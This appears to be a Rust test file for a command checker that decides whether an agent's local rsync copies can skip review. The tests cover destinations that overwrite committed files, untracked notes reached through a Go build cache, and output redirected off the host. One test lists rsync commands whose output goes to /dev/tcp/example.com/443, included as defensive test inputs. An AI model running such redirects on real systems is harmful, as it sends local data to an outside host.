#![cfg(unix)]

//! A local `rsync` copy is only contained into a destination it cannot
//! clobber, and only while nothing it prints can leave the host.

use crate::pretool_git_session_ops::{git, session, Session};

const CONTAINED: &str = "native_workspace_containment_required";

fn assert_stays_reviewed(session: &Session, command: &str) {
    let result = session.evaluate_at(command, &session.primary);
    assert_ne!(result.minimum_action, "allow", "{command}");
    assert_ne!(result.reason_code, CONTAINED, "{command}");
}

#[test]
fn a_copy_into_committed_files_keeps_its_review() {
    let session = session("rsync-overwrite");
    let assets = session.primary.join("assets");
    std::fs::create_dir(&assets).unwrap();
    std::fs::write(assets.join("logo.txt"), "committed\n").unwrap();
    git(&session.home, &session.primary, &["add", "assets"]);
    git(
        &session.home,
        &session.primary,
        &["commit", "--quiet", "-m", "assets"],
    );
    for command in [
        "rsync -a src/ assets/",
        "rsync -a src/ assets",
        "rsync -a src/ lib/ assets/",
        "rsync -a src/ tracked.txt",
        "rsync -a src/ .",
        "mkdir -p assets && rsync -a src/ assets/",
    ] {
        assert_stays_reviewed(&session, command);
    }
}

#[test]
fn a_redirect_beyond_dev_null_keeps_the_review() {
    let session = session("rsync-redirect");
    for command in [
        "rsync -a src/ fresh/ >/dev/tcp/example.com/443",
        "rsync -a src/ fresh/ 2>/dev/tcp/example.com/443",
        "rsync -a src/ fresh/ >& /dev/tcp/example.com/443",
        "rsync -a src/ fresh/>/dev/tcp/example.com/443",
        "rsync -a src/ fresh/>log>/dev/tcp/example.com/443",
    ] {
        assert_stays_reviewed(&session, command);
    }
}

/// A destination that only passes through a Go build cache is judged where it
/// lands: `.gocache/../notes` overwrites untracked notes, not the cache.
#[test]
fn a_copy_through_a_go_build_cache_into_untracked_work_keeps_its_review() {
    let session = session("rsync-through-go-cache");
    let cache = session.primary.join(".gocache");
    std::fs::create_dir_all(cache.join("ec")).unwrap();
    std::fs::write(
        cache.join("README"),
        "This directory holds cached build artifacts from the Go build system.\n\
Run \"go clean -cache\" if the directory is getting too large.\n\
Run \"go clean -fuzzcache\" to delete the fuzz cache.\n\
See golang.org to learn more about Go.\n",
    )
    .unwrap();
    std::fs::write(cache.join("trim.txt"), "1765790000").unwrap();
    std::fs::write(cache.join("ec").join(format!("{}-a", "e".repeat(64))), "x").unwrap();
    std::fs::create_dir(session.primary.join("notes")).unwrap();
    std::fs::write(session.primary.join("notes/draft.md"), "draft\n").unwrap();
    for command in [
        "rsync -a src/ .gocache/../notes/",
        "rsync -a src/ ./.gocache/ec/../../notes",
        // The cache counts as holding no work only for a removal: an earlier
        // copy could plant a link there that a later copy follows.
        "rsync -a src/ .gocache/",
        "rsync -a src/ .gocache/ && rsync -a src/ .gocache/alias/",
    ] {
        assert_stays_reviewed(&session, command);
    }
}
